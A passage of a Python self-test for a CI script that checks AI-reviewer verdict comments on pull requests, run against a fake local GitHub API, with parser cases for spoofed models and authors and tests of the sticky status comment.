#!/usr/bin/env python3
"""Self-test for ci/gemini-verdict-check.py.

No network: every API call goes to a fake GitHub started on a loopback port.

Two kinds of proof:

  * The parser, against the two verdict comments actually posted on PR 90 and
    against fourteen adversarial shapes. The PR 90 comments are fixtures, not
    reconstructions, so a change that stops accepting them fails here.
  * The behaviour around the sticky comment: creation, update, recreation after
    deletion, stale transitions, duplicate collapse, API failures and the
    pagination limits. Each scenario runs the real script as a subprocess with a
    real event file, so the entry point is exercised, not just the functions.

It also reads the workflow file and asserts the security boundary statically:
every expression in it, where each one lands, and that no event-controlled value
can reach a shell command.

Run: python3 ci/gemini-verdict-selftest.py
"""
import http.server
import json
import os
import re
import subprocess
import sys
import tempfile
import time
import threading

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
SCRIPT = os.path.join(HERE, "gemini-verdict-check.py")
WORKFLOW = os.path.join(ROOT, ".github", "workflows", "gemini-verdict-check.yml")

HEAD = "f41e16054f1ae741413728d20896ec9d9e567470"
OLD = "f3adc97053d6b0612217975030fc4437539f6e21"
NEW = "0a16202b1d2f0d4f1a9b6c0d5e7f8a9b0c1d2e3f"
BASE = "ab86f809fb105beacfa9d2132ee27bb52426f77f"
MERGE_BASE = "7c73632c2d4a1f3e5b6c7d8e9f0a1b2c3d4e5f60"
OFF_BRANCH = "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef"
BOT = "github-actions[bot]"
MARKER = "<!-- gemini-verdict-check:v1 -->"

# The change set the fake comparison reports, and the identity of it. The identity is computed
# by the script's own function, so the fixture and the code cannot disagree about the format.
FILES = [
    {"filename": "ci/gemini-verdict-check.py", "status": "modified",
     "additions": 120, "deletions": 4, "sha": "1" * 40},
    {"filename": "docs/governance/review-procedure.md", "status": "modified",
     "additions": 18, "deletions": 2, "sha": "2" * 40},
]


def _script():
    import importlib.util
    spec = importlib.util.spec_from_file_location("gvc_fixture", SCRIPT)
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


G = _script()
DIFF = G.diff_identity({"files": FILES})

results = []


def check(name, ok, detail=""):
    results.append((name, bool(ok), detail))
    print("%-4s %s%s" % ("ok" if ok else "FAIL", name, ("  [%s]" % detail) if detail and not ok else ""))


# --------------------------------------------------------------------------- #
# Fake GitHub
# --------------------------------------------------------------------------- #
class Fake:
    def __init__(self):
        self.prs = {}
        self.comments = []
        self.next_id = 5000
        self.calls = []
        self.fail = {}          # ("GET", "pulls") -> 500
        self.posts = 0
        self.patches = 0
        self.deletes = 0
        # ("GET", "comments", page) -> cut short, on the next request only or on every one. The
        # method is part of the key: every response the fake sends passes through the truncation,
        # writes included, so a fault that means "the read was cut short" must not be able to land
        # on a write just because the write answered first (issue 120, item 20).
        self.truncate_once = set()
        self.truncate_always = set()
        self.compare = {}              # base sha -> a canned comparison response
        self.pull_reads = {}           # pull request number -> how many times it was read
        self.head_after_first = {}     # pull request number -> the head a later read shows
        self.lose_reply = set()        # ("POST", "PATCH") -> the write lands and its reply is dropped

    def add_pr(self, number, head, state="open", merged=False, author="iammohammedashraf",
               base=BASE):
        self.prs[number] = {
            "number": number, "state": state, "merged": merged, "title": "fixture",
            "user": {"login": author}, "head": {"sha": head},
            "base": {"sha": base, "ref": "main"},
        }

    def add_comment(self, body, author="iammohammedashraf", created="2026-12-05T12:00:00Z",
                    ctype="User"):
        self.next_id += 1
        c = {"id": self.next_id, "body": body, "created_at": created, "updated_at": created,
             "user": {"login": author, "type": ctype},
             "html_url": "https://github.com/o/r/pull/1#issuecomment-%d" % self.next_id}
        self.comments.append(c)
        return c

    def sticky(self):
        return [c for c in self.comments
                if MARKER in c["body"] and c["user"]["login"] == BOT]


class Handler(http.server.BaseHTTPRequestHandler):
    fake = None

    def log_message(self, *a):
        pass

    def _send(self, code, payload=None):
        body = json.dumps(payload).encode() if payload is not None else b""
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if body and self._truncated():
            # Announce the full length, then send half of it and close: the client
            # sees IncompleteRead, or a body that will not parse.
            self.wfile.write(body[: max(1, len(body) // 2)])
            self.wfile.flush()
            self.close_connection = True
            return
        self.wfile.write(body)

    def _lost(self, code, payload):
        """Announce a response and drop it: the write landed, the caller cannot know that."""
        body = json.dumps(payload).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body[: max(1, len(body) // 2)])
        self.wfile.flush()
        self.close_connection = True

    def _truncated(self):
        f = self.fake
        family = "comments" if "/comments" in self.path else "pulls"
        page = 1
        m = re.search(r"[?&]page=(\d+)", self.path)
        if m:
            page = int(m.group(1))
        key = (self.command, family, page)
        if key in f.truncate_always:
            return True
        if key in f.truncate_once:
            f.truncate_once.discard(key)
            return True
        return False

    def _fail(self, key):
        code = self.fake.fail.get((self.command, key))
        if code:
            self._send(code, {"message": "injected failure"})
            return True
        return False

    def do_GET(self):
        f = self.fake
        f.calls.append(("GET", self.path))
        m = re.match(r"^/repos/[^/]+/[^/]+/compare/([0-9a-fA-F]+)\.\.\.([0-9a-fA-F]+)$", self.path)
        if m:
            if self._fail("compare"):
                return
            a, b = m.group(1).lower(), m.group(2).lower()
            if a in f.compare:
                return self._send(200, f.compare[a])
            if a == OFF_BRANCH.lower():
                return self._send(200, {"status": "diverged", "files": []})
            if b in (HEAD.lower(), NEW.lower()):
                # compare(base...head) and compare(merge base...head): one merge base and one
                # change set, which is what the scope fields describe.
                return self._send(200, {"status": "ahead",
                                        "merge_base_commit": {"sha": MERGE_BASE},
                                        "files": FILES})
            # compare(base...live base): an ancestry question about the base branch.
            return self._send(200, {"status": "ahead" if a != b else "identical",
                                    "merge_base_commit": {"sha": a}, "files": []})
        m = re.match(r"^/repos/[^/]+/[^/]+/pulls/(\d+)$", self.path)
        if m:
            if self._fail("pulls"):
                return
            n = int(m.group(1))
            pr = f.prs.get(n)
            if pr is None:
                return self._send(404, {"message": "no pr"})
            f.pull_reads[n] = f.pull_reads.get(n, 0) + 1
            if f.pull_reads[n] > 1 and n in f.head_after_first:
                # The pull request moved after the first read, so a later read shows another
                # head. A command that resolves the head itself sees this one.
                pr = dict(pr, head={"sha": f.head_after_first[n]})
            return self._send(200, pr)
        m = re.match(r"^/repos/[^/]+/[^/]+/issues/(\d+)/comments", self.path)
        if m:
            if self._fail("comments"):
                return
            q = dict(p.split("=") for p in (self.path.split("?")[1].split("&") if "?" in self.path else []))
            per = int(q.get("per_page", 30))
            page = int(q.get("page", 1))
            start = (page - 1) * per
            return self._send(200, f.comments[start:start + per])
        self._send(404, {"message": "no route"})

    def do_POST(self):
        f = self.fake
        f.calls.append(("POST", self.path))
        m = re.match(r"^/repos/[^/]+/[^/]+/issues/(\d+)/comments$", self.path)
        payload = self._read()
        if not m:
            return self._send(404, {"message": "no route"})
        if self._fail("post"):
            return
        f.next_id += 1
        c = {"id": f.next_id, "body": payload.get("body", ""),
             "created_at": "2026-12-05T13:00:00Z", "updated_at": "2026-12-05T13:00:00Z",
             "user": {"login": BOT, "type": "Bot"},
             "html_url": "https://github.com/o/r/pull/%s#issuecomment-%d" % (m.group(1), f.next_id)}
        f.comments.append(c)
        f.posts += 1
        if "POST" in f.lose_reply:
            f.lose_reply.discard("POST")
            return self._lost(201, c)
        self._send(201, c)

    def _read(self):
        raw = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        self.last_body = raw.decode() if raw else "{}"
        return json.loads(self.last_body or "{}")

    def do_PATCH(self):
        f = self.fake
        f.calls.append(("PATCH", self.path))
        payload = self._read()
        m = re.match(r"^/repos/[^/]+/[^/]+/issues/comments/(\d+)$", self.path)
        if not m:
            return self._send(404, {"message": "no route"})
        if self._fail("patch"):
            return
        for c in f.comments:
            if c["id"] == int(m.group(1)):
                c["body"] = payload.get("body", c["body"])
                c["updated_at"] = "2026-12-05T13:00:00Z"
                f.patches += 1
                if "PATCH" in f.lose_reply:
                    f.lose_reply.discard("PATCH")
                    return self._lost(200, c)
                return self._send(200, c)
        self._send(404, {"message": "no comment"})

    def do_DELETE(self):
        f = self.fake
        f.calls.append(("DELETE", self.path))
        m = re.match(r"^/repos/[^/]+/[^/]+/issues/comments/(\d+)$", self.path)
        if not m:
            return self._send(404, {"message": "no route"})
        if self._fail("delete"):
            return
        before = len(f.comments)
        f.comments = [c for c in f.comments if c["id"] != int(m.group(1))]
        f.deletes += 1
        self._send(204 if len(f.comments) < before else 404, None)


def start_fake(fake):
    Handler.fake = fake
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, "http://127.0.0.1:%d" % srv.server_address[1]


def run(api_url, event_name, event, extra_env=None):
    env = dict(os.environ)
    env.update({
        "GITHUB_API_URL": api_url,
        "GITHUB_TOKEN": "test-token",
        "GITHUB_REPOSITORY": "o/r",
        "GITHUB_EVENT_NAME": event_name,
        "GITHUB_SERVER_URL": "https://github.com",
        "GITHUB_RUN_ID": "424242",
        "ALLOWED_AUTHORS": "iammohammedashraf",
        "ALLOWED_MODELS": "Gemini 3.5 Flash Lite|gemini-3.5-flash-lite",
    })
    env.update(extra_env or {})
    tmp = tempfile.mkdtemp()
    ev = os.path.join(tmp, "event.json")
    summary = os.path.join(tmp, "summary.md")
    with open(ev, "w") as f:
        json.dump(event, f)
    env["GITHUB_EVENT_PATH"] = ev
    env["GITHUB_STEP_SUMMARY"] = summary
    proc = subprocess.run([sys.executable, SCRIPT], env=env, capture_output=True, text=True, timeout=90)
    out = open(summary).read() if os.path.exists(summary) else ""
    return proc, out


def issue_comment_event(number, body="hello", is_pr=True):
    issue = {"number": number, "title": "fixture", "body": "pr body"}
    if is_pr:
        issue["pull_request"] = {"url": "https://api.github.com/repos/o/r/pulls/%d" % number}
    return {"action": "created", "issue": issue, "comment": {"body": body, "id": 1}}


def pr_target_event(number, action="synchronize"):
    return {"action": action, "number": number,
            "pull_request": {"number": number, "title": "fixture", "body": "pr body",
                             "head": {"sha": HEAD, "ref": "feat/x"}}}


def verdict(verdict_word="APPROVE", head=HEAD, findings="none", base=BASE,
            merge_base=MERGE_BASE, diff=DIFF, omit=(),
            model="Gemini 3.5 Flash Lite (`gemini-3.5-flash-lite`) through Google AI Studio, 5 December 2026",
            platform=None, run="gemini-3.5-flash-lite", run_in_block=False):
    lines = ["VERDICT: %s" % verdict_word, "HEAD: %s" % head, "BASE: %s" % base,
             "MERGE-BASE: %s" % merge_base, "DIFF-SHA256: %s" % diff]
    if platform is not None:
        lines.append("PLATFORM: %s" % platform)
    if run is not None and run_in_block:
        lines.append("RUN: %s" % run)
    lines.append("FINDINGS: %s" % findings)
    lines = [l for l in lines if l.split(":", 1)[0] not in omit]
    outside = ""
    if run is not None and not run_in_block and "RUN" not in omit:
        # D-101: the operator's statement of the run settings, outside the reviewer's block.
        outside = "RUN: %s\n\n" % run
    return ("## Gemini verdict \u2014 head `%s`\n\n%s```\n%s\n```\n\n"
            "- Model: %s\n- Head reviewed: `%s`\n" % (head, outside, "\n".join(lines), model, head))


# --------------------------------------------------------------------------- #
# 1. Parser
# --------------------------------------------------------------------------- #
def parser_tests():
    import importlib.util
    spec = importlib.util.spec_from_file_location("gvc", SCRIPT)
    g = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(g)
    g.ALLOWED_AUTHORS = ["iammohammedashraf"]
    g.ALLOWED_MODELS = ["Gemini 3.5 Flash Lite|gemini-3.5-flash-lite"]

    def live(base=BASE, merge_base=MERGE_BASE, diff=DIFF):
        return {"base": BASE, "merge_base": merge_base, "diff_sha": diff,
                "ancestors": {BASE: True, OLD: True, OFF_BRANCH: False}}

    # Issue 120, item 18: the key-line pattern's prefix had three quantifiers that could all match
    # the same characters, so a long line of decoration that never reached a key cost time faster than
    # the line grew: a line of 12,000 characters that never reaches a key took about 2.6 seconds, and a
    # comment is written by a person or
    # a model and can carry any text. The bound below is generous for a linear scan and far below what
    # the old pattern cost, so it fails on the old code and passes on the new.
    long_line = " " * 12000 + "x"
    started = time.time()
    parsed = g.parse(verdict().replace("VERDICT: APPROVE", long_line + "\nVERDICT: APPROVE"))
    elapsed = time.time() - started
    check("a verdict block with a 12,000-character line of decoration parses in bounded time",
          parsed is not None and parsed["verdict"] == "APPROVE" and elapsed < 1.0,
          "%.3fs, parsed=%r" % (elapsed, None if parsed is None else parsed["verdict"]))

    def state_for(body, author="iammohammedashraf", scope=None, created_at="2026-12-05T13:00:00Z"):
        p = g.parse(body)
        if p is None:
            return "NOT_A_VERDICT", "-"
        st, rs = g.classify(p, HEAD, created_at)
        if st == "CURRENT":
            problem = g.scope_problem(p, live() if scope is None else scope)
            if problem is not None:
                st, rs = problem
        if author not in g.ALLOWED_AUTHORS:
            st, rs = "INVALID", "author not on allowlist"
        return st, rs

    cases = [
        # The two real PR 90 verdicts are fixtures, not reconstructions. They were posted before
        # the block carried a scope, so under the scope rule they are evidence for the head they
        # name and for nothing else: INCOMPLETE, not current. The intended break is asserted here
        # rather than by deleting the fixtures.
        ("real PR 90 verdict, no scope fields", REAL_PR90_APPROVE, "iammohammedashraf", "INCOMPLETE"),
        ("real PR 90 verdict at an older head, no scope fields", REAL_PR90_OLD, "iammohammedashraf", "INCOMPLETE"),
        ("approve with a scope that is the live scope", verdict(), "iammohammedashraf", "CURRENT"),
        ("reject with findings", verdict("REJECT", findings="1. reads the wrong line"), "iammohammedashraf", "CURRENT"),
        ("short SHA", verdict(head=HEAD[:7]), "iammohammedashraf", "INCOMPLETE"),
        ("41-character SHA", verdict(head=HEAD + "a"), "iammohammedashraf", "INCOMPLETE"),
        ("no BASE line", verdict(omit={"BASE"}), "iammohammedashraf", "INCOMPLETE"),
        ("no MERGE-BASE line", verdict(omit={"MERGE-BASE"}), "iammohammedashraf", "INCOMPLETE"),
        ("no DIFF-SHA256 line", verdict(omit={"DIFF-SHA256"}), "iammohammedashraf", "INCOMPLETE"),
        ("a DIFF-SHA256 that is not a digest", verdict(diff="abc123"), "iammohammedashraf", "INCOMPLETE"),
        ("a BASE that is not a full SHA", verdict(base="abc123"), "iammohammedashraf", "INCOMPLETE"),
        ("the sha256: prefix is accepted", verdict(diff="sha256:" + DIFF), "iammohammedashraf", "CURRENT"),
        ("a base the base branch does not contain", verdict(base=OFF_BRANCH), "iammohammedashraf", "STALE SCOPE"),
        ("a merge base that is not the live merge base", verdict(merge_base=OLD), "iammohammedashraf", "STALE SCOPE"),
        ("a change set that is not the live change set", verdict(diff="3" * 64), "iammohammedashraf", "STALE SCOPE"),
        ("a base older than the tip, same merge base and change set", verdict(base=OLD), "iammohammedashraf", "CURRENT"),
        ("no FINDINGS line", "```\nVERDICT: APPROVE\nHEAD: %s\nBASE: %s\nMERGE-BASE: %s\nDIFF-SHA256: %s\n```\n- Model: Gemini 3.5 Flash Lite (`gemini-3.5-flash-lite`) through Google AI Studio\n" % (HEAD, BASE, MERGE_BASE, DIFF), "iammohammedashraf", "INCOMPLETE"),
        ("verdict word LGTM", verdict("LGTM"), "iammohammedashraf", "INVALID"),
        ("unapproved model", verdict(model="Gemini 3 Pro (`gemini-3-pro`) through Google AI Studio"), "iammohammedashraf", "INVALID"),
        ("unapproved route", verdict(model="Gemini 3.5 Flash Lite (`gemini-3.5-flash-lite`) through ChatGPT"), "iammohammedashraf", "INVALID"),
        ("route swapped, id smuggled", verdict(model="ChatGPT (`gemini-3.5-flash-lite`) through Google AI Studio"), "iammohammedashraf", "INVALID"),
        ("display name wrong, id right", verdict(model="Gemini 3 Pro (`gemini-3.5-flash-lite`) through Google AI Studio"), "iammohammedashraf", "INVALID"),
        ("no Model line", "```\nVERDICT: APPROVE\nHEAD: %s\nBASE: %s\nMERGE-BASE: %s\nDIFF-SHA256: %s\nFINDINGS: none\n```\n" % (HEAD, BASE, MERGE_BASE, DIFF), "iammohammedashraf", "INVALID"),
        ("a Model line that names another model, with the platform statement beside it",
         "```\nVERDICT: APPROVE\nHEAD: %s\nBASE: %s\nMERGE-BASE: %s\nDIFF-SHA256: %s\n"
         "PLATFORM: Gemini 3.5 Flash Lite (gemini-3.5-flash-lite), run settings and response header\n"
         "Model: anthropic/claude-3.5-sonnet\nFINDINGS: none\n```\n"
         % (HEAD, BASE, MERGE_BASE, DIFF), "iammohammedashraf", "CURRENT", "2026-12-19T22:00:00Z"),
        ("a Model line that names another model and no platform statement",
         "```\nVERDICT: APPROVE\nHEAD: %s\nBASE: %s\nMERGE-BASE: %s\nDIFF-SHA256: %s\n"
         "Model: anthropic/claude-3.5-sonnet\nFINDINGS: none\n```\n"
         % (HEAD, BASE, MERGE_BASE, DIFF), "iammohammedashraf", "INVALID"),
        ("a platform statement that names an unapproved route",
         "```\nVERDICT: APPROVE\nHEAD: %s\nBASE: %s\nMERGE-BASE: %s\nDIFF-SHA256: %s\n"
         "PLATFORM: anthropic/claude-3.5-sonnet\nModel: anthropic/claude-3.5-sonnet\n"
         "FINDINGS: none\n```\n" % (HEAD, BASE, MERGE_BASE, DIFF), "iammohammedashraf", "INVALID"),
        ("outsider, perfect format", verdict(), "random-contributor", "INVALID"),
        ("lookalike login", verdict(), "iammohammedashraff", "INVALID"),
        # CodeRabbit on PR 181: GEMINI_NAME required whitespace after "gemini", so a hyphenated
        # selector was invisible and a second model could be named next to the approved one.
        ("two hyphenated selectors on one line", verdict(model="gemini-3.5-flash-lite gemini-3-pro"), "iammohammedashraf", "INVALID"),
        ("approved selector plus a second model in full form", verdict(model="Gemini 3.5 Flash Lite (`gemini-3.5-flash-lite`) and gemini-3-pro"), "iammohammedashraf", "INVALID"),
        ("bare approved selector", verdict(model="gemini-3.5-flash-lite"), "iammohammedashraf", "CURRENT"),
        ("the same approved selector twice", verdict(model="gemini-3.5-flash-lite gemini-3.5-flash-lite"), "iammohammedashraf", "CURRENT"),
        ("approved selector plus an unapproved display name", verdict(model="Gemini 3.5 Flash Lite (`gemini-3.5-flash-lite`) Gemini 3 Pro"), "iammohammedashraf", "INVALID"),
        ("approved Model with missing Platform after effective date", verdict(), "iammohammedashraf", "INVALID", "2026-12-19T22:00:00Z"),
        ("approved Model with unapproved Platform after effective date", verdict(platform="anthropic/claude-3.5-sonnet"), "iammohammedashraf", "INVALID", "2026-12-19T22:00:00Z"),
        ("old verdict without Platform is judged by its approved Model", verdict(), "iammohammedashraf", "CURRENT", "2026-12-19T21:59:59Z"),
        ("unknown creation time requires the operator's RUN line", verdict(run=None), "iammohammedashraf", "INVALID", None),
        # D-101: from 2026-12-21T18:00:00Z the operator's RUN line decides, and the reviewer's
        # own Model and PLATFORM lines decide nothing.
        ("after the RUN rule, an approved RUN line outside the block",
         verdict(), "iammohammedashraf", "CURRENT", "2026-12-21T18:00:00Z"),
        ("after the RUN rule, a reviewer Model line naming another vendor does not decide",
         verdict(model="anthropic/claude-3.5-sonnet"), "iammohammedashraf", "CURRENT", "2026-12-21T18:00:00Z"),
        ("after the RUN rule, no RUN line",
         verdict(run=None), "iammohammedashraf", "INVALID", "2026-12-21T18:00:00Z"),
        ("after the RUN rule, a RUN line that names an unapproved model",
         verdict(run="gemini-3-pro"), "iammohammedashraf", "INVALID", "2026-12-21T18:00:00Z"),
        ("after the RUN rule, a RUN line naming another vendor",
         verdict(run="anthropic/claude-3.5-sonnet"), "iammohammedashraf", "INVALID", "2026-12-21T18:00:00Z"),
        ("after the RUN rule, a RUN line inside the block is not the operator's statement",
         verdict(run="gemini-3.5-flash-lite", run_in_block=True, omit=("PLATFORM",)),
         "iammohammedashraf", "INVALID", "2026-12-21T18:00:00Z"),
        ("after the RUN rule, the RUN line accepts the display name with the id",
         verdict(run="Gemini 3.5 Flash Lite (gemini-3.5-flash-lite)"),
         "iammohammedashraf", "CURRENT", "2026-12-21T18:00:00Z"),
        ("before the PLATFORM rule, an approved Model alone still decides and no RUN line is required",
         verdict(model="gemini-3.5-flash-lite", run=None), "iammohammedashraf", "CURRENT", "2026-12-19T21:59:59Z"),
        ("plain discussion", "Nice fix, thanks.", "iammohammedashraf", "NOT_A_VERDICT"),
        ("unfenced prose that merely mentions the words", "VERDICT: APPROVE and HEAD: %s somewhere in prose" % HEAD, "iammohammedashraf", "NOT_A_VERDICT"),
    ]
    for case in cases:
        name, body, author, want = case[:4]
        created_at = case[4] if len(case) > 4 else "2026-12-05T13:00:00Z"
        got, reason = state_for(body, author, created_at=created_at)
        check("parser: %s" % name, got == want, "got %s (%s)" % (got, reason))
    check("parser: %d cases executed" % len(cases), len(cases) == 47, "count %d" % len(cases))

    # The scope comparison on its own, so a change to it is caught without a comment body.
    p = g.parse(verdict())
    check("scope: a verdict against the live scope has no problem",
          g.scope_problem(p, live()) is None)
    st, rs = g.scope_problem(p, live(merge_base=OLD))
    check("scope: a different merge base is STALE SCOPE", st == "STALE SCOPE", "%s %s" % (st, rs))
    check("scope: the reason names both merge bases", MERGE_BASE[:12] in rs and OLD[:12] in rs, rs)
    st, rs = g.scope_problem(p, live(diff="0" * 64))
    check("scope: a different change set is STALE SCOPE", st == "STALE SCOPE", "%s %s" % (st, rs))
    st, rs = g.scope_problem(g.parse(verdict(base=OFF_BRANCH)), live())
    check("scope: a base off the branch is STALE SCOPE", st == "STALE SCOPE", "%s %s" % (st, rs))
    st, rs = g.scope_problem(p, {"base": BASE, "merge_base": MERGE_BASE, "diff_sha": DIFF,
                                 "ancestors": {BASE: None}})
    check("scope: an ancestry that could not be read is UNVERIFIED, not stale and not current", st == "UNVERIFIED", "%s %s" % (st, rs))
    check("scope: without live data the head alone is compared",
          g.scope_problem(p, None) is None)


def diff_identity_tests():
    """The identity has to be stable, sensitive to every field, and refuse a partial list."""
    a = G.diff_identity({"files": FILES})
    b = G.diff_identity({"files": list(reversed(FILES))})
    check("identity: independent of the order GitHub lists the files in", a == b, "%s %s" % (a, b))
    check("identity: a digest", len(a) == 64 and all(c in "0123456789abcdef" for c in a), a)
    changed = [dict(FILES[0], additions=121), FILES[1]]
    check("identity: a changed line count changes it", G.diff_identity({"files": changed}) != a)
    renamed = [dict(FILES[0], previous_filename="ci/old.py"), FILES[1]]
    check("identity: a rename changes it", G.diff_identity({"files": renamed}) != a)
    check("identity: no files is the digest of nothing",
          G.diff_identity({"files": []}) == G.diff_identity({}), "empty")
    try:
        G.diff_identity({"files": [FILES[0]] * G.MAX_DIFF_FILES})
        check("identity: a list at the comparison's cap is refused", False, "no exception")
    except G.CheckError:
        check("identity: a list at the comparison's cap is refused", True)


# --------------------------------------------------------------------------- #
# 2. Sticky comment behaviour
# --------------------------------------------------------------------------- #
def sticky_tests():
    fake = Fake()
    fake.add_pr(7, HEAD)
    fake.add_comment(verdict(), created="2026-12-05T12:00:00Z")
    srv, url = start_fake(fake)
    try:
        proc, out = run(url, "issue_comment", issue_comment_event(7))
        check("create: exit 0", proc.returncode == 0, proc.stderr[-300:])
        check("create: exactly one sticky", len(fake.sticky()) == 1, "found %d" % len(fake.sticky()))
        body = fake.sticky()[0]["body"] if fake.sticky() else ""
        check("create: reports CURRENT APPROVAL", "CURRENT APPROVAL" in body, body[:120])
        check("create: carries the advisory disclaimer", "not a required check" in body and "not a merge gate" in body)
        check("create: carries the transcriber limitation",
              "also the repository owner" in body and "cannot establish that Gemini actually produced" in body)
        check("create: carries the marker", body.startswith(MARKER))
        check("create: states the freshness limitation",
              "Freshness." in body and "does not move it" in body, body[:200])
        check("create: names the event and says what does not trigger a recalculation",
              "issue_comment" in body and "review submission does not trigger it" in body, body[:400])
        check("create: the heading dates the status rather than claiming it is current now",
              "(as of " in body and "means current at the moment checked" in body, body[:200])

        posts_before = fake.posts
        proc, out = run(url, "pull_request_target", pr_target_event(7))
        check("update: still one sticky", len(fake.sticky()) == 1)
        check("update: patched, not reposted", fake.patches >= 1 and len(fake.sticky()) == 1)
        check("update: exit 0", proc.returncode == 0, proc.stderr[-300:])

        # deleted: the sticky is gone and a deletion event arrives
        fake.comments = [c for c in fake.comments if not (MARKER in c["body"])]
        proc, out = run(url, "issue_comment", issue_comment_event(7, body="deleted"))
        check("recreate after deletion: one sticky again", len(fake.sticky()) == 1)

        # stale transition: the head moves on, and a comment run is what recalculates it
        fake.add_pr(7, NEW)
        proc, out = run(url, "issue_comment", issue_comment_event(7, body="a comment after the push"))
        body = fake.sticky()[0]["body"]
        check("stale: reports STALE", "STALE" in body, body[:120])
        check("stale: still one sticky", len(fake.sticky()) == 1)
        check("stale: the comment run recalculated against the head the pull request has now",
              NEW in body, body[:400])

        # a rejection at the current head
        fake.add_pr(7, HEAD)
        fake.add_comment(verdict("REJECT", findings="the display check reads the wrong line"),
                         created="2026-12-05T12:30:00Z")
        proc, out = run(url, "pull_request_target", pr_target_event(7))
        body = fake.sticky()[0]["body"]
        check("rejection: reports CURRENT REJECTION", "CURRENT REJECTION" in body, body[:120])
        check("rejection: quotes the findings", "reads the wrong line" in body)

        # conflict: an earlier verdict edited after the newest one
        earlier = [c for c in fake.comments if c["user"]["login"] == "iammohammedashraf"][0]
        earlier["updated_at"] = "2026-12-05T14:00:00Z"
        proc, out = run(url, "pull_request_target", pr_target_event(7))
        body = fake.sticky()[0]["body"]
        check("conflict: reports CONFLICT", "CONFLICT" in body, body[:120])

        # duplicate collapse: two stickies exist, one survives
        fake.add_comment(MARKER + "\nstale duplicate", author=BOT, ctype="Bot")
        before = len(fake.sticky())
        proc, out = run(url, "pull_request_target", pr_target_event(7))
        check("duplicates: collapsed to one", len(fake.sticky()) == 1, "was %d" % before)
        check("duplicates: the extra one was deleted", fake.deletes >= 1)
    finally:
        srv.shutdown()


# --------------------------------------------------------------------------- #
# 3. Concurrency, failures, pagination, non-PR events
# --------------------------------------------------------------------------- #
def robustness_tests():
    # concurrent creation
    fake = Fake()
    fake.add_pr(8, HEAD)
    fake.add_comment(verdict())
    srv, url = start_fake(fake)
    try:
        procs = [subprocess.Popen([sys.executable, SCRIPT], env=_env(url, "pull_request_target", pr_target_event(8)),
                                  stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True) for _ in range(2)]
        codes = [p.wait(timeout=90) for p in procs]
        check("concurrent: both runs exit 0", codes == [0, 0], str(codes))
        run(url, "pull_request_target", pr_target_event(8))
        check("concurrent: converges to one sticky", len(fake.sticky()) == 1, "found %d" % len(fake.sticky()))
    finally:
        srv.shutdown()

    # API failure on the pull request read
    fake = Fake()
    fake.add_pr(9, HEAD)
    fake.fail[("GET", "pulls")] = 500
    srv, url = start_fake(fake)
    try:
        proc, out = run(url, "pull_request_target", pr_target_event(9))
        check("api failure (PR read): exit 0", proc.returncode == 0, proc.stderr[-300:])
        check("api failure (PR read): UNVERIFIED in summary", "UNVERIFIED" in out, out[:200])
        check("api failure (PR read): no false approval", "CURRENT APPROVAL" not in out)
        check("api failure (PR read): sticky says UNVERIFIED",
              bool(fake.sticky()) and "UNVERIFIED" in fake.sticky()[0]["body"])
    finally:
        srv.shutdown()

    # API failure on the comment list
    fake = Fake()
    fake.add_pr(10, HEAD)
    fake.fail[("GET", "comments")] = 403
    srv, url = start_fake(fake)
    try:
        proc, out = run(url, "pull_request_target", pr_target_event(10))
        check("api failure (comments): UNVERIFIED", "UNVERIFIED" in out and proc.returncode == 0, out[:200])
    finally:
        srv.shutdown()

    # API failure when writing the sticky
    fake = Fake()
    fake.add_pr(11, HEAD)
    fake.add_comment(verdict())
    fake.fail[("POST", "post")] = 403
    srv, url = start_fake(fake)
    try:
        proc, out = run(url, "pull_request_target", pr_target_event(11))
        check("api failure (comment write): exit 0", proc.returncode == 0, proc.stderr[-300:])
        check("api failure (comment write): says so in the summary",
              "status comment write failed" in out, out[:200])
    finally:
        srv.shutdown()

    # pagination: the verdict is on the third page
    fake = Fake()
    fake.add_pr(12, HEAD)
    for i in range(250):
        fake.add_comment("filler %d" % i, author="coderabbitai[bot]", created="2026-12-05T09:%02d:00Z" % (i % 60))
    fake.add_comment(verdict(), created="2026-12-05T12:00:00Z")
    srv, url = start_fake(fake)
    try:
        proc, out = run(url, "pull_request_target", pr_target_event(12))
        check("pagination: finds a verdict on page 3", "CURRENT APPROVAL" in out, out[:200])
    finally:
        srv.shutdown()

    # pagination cap
    fake = Fake()
    fake.add_pr(13, HEAD)
    for i in range(1010):
        fake.add_comment("filler %d" % i, author="coderabbitai[bot]")
    srv, url = start_fake(fake)
    try:
        proc, out = run(url, "pull_request_target", pr_target_event(13))
        check("pagination cap: UNVERIFIED rather than a guess", "UNVERIFIED" in out, out[:200])
    finally:
        srv.shutdown()

    # an issue comment that is not on a pull request
    fake = Fake()
    srv, url = start_fake(fake)
    try:
        proc, out = run(url, "issue_comment", issue_comment_event(14, is_pr=False))
        check("non-PR comment: not applicable", "not applicable" in out, out[:200])
        check("non-PR comment: nothing posted", fake.sticky() == [] and fake.posts == 0)
    finally:
        srv.shutdown()

    # a marker spoof from a human account is neither edited nor trusted
    fake = Fake()
    fake.add_pr(15, HEAD)
    spoof = fake.add_comment(MARKER + "\n" + verdict(), author="attacker")
    srv, url = start_fake(fake)
    try:
        proc, out = run(url, "pull_request_target", pr_target_event(15))
        check("marker spoof: the human comment was not edited", spoof["body"].startswith(MARKER + "\n" + verdict()[:10]))
        check("marker spoof: reported as INVALID", "INVALID" in (fake.sticky()[0]["body"] if fake.sticky() else ""))
        check("marker spoof: our own sticky still created", len(fake.sticky()) == 1)
    finally:
        srv.shutdown()


def _env(api_url, event_name, event):
    env = dict(os.environ)
    tmp = tempfile.mkdtemp()
    ev = os.path.join(tmp, "event.json")
    json.dump(event, open(ev, "w"))
    env.update({
        "GITHUB_API_URL": api_url, "GITHUB_TOKEN": "t", "GITHUB_REPOSITORY": "o/r",
        "GITHUB_EVENT_NAME": event_name, "GITHUB_EVENT_PATH": ev,
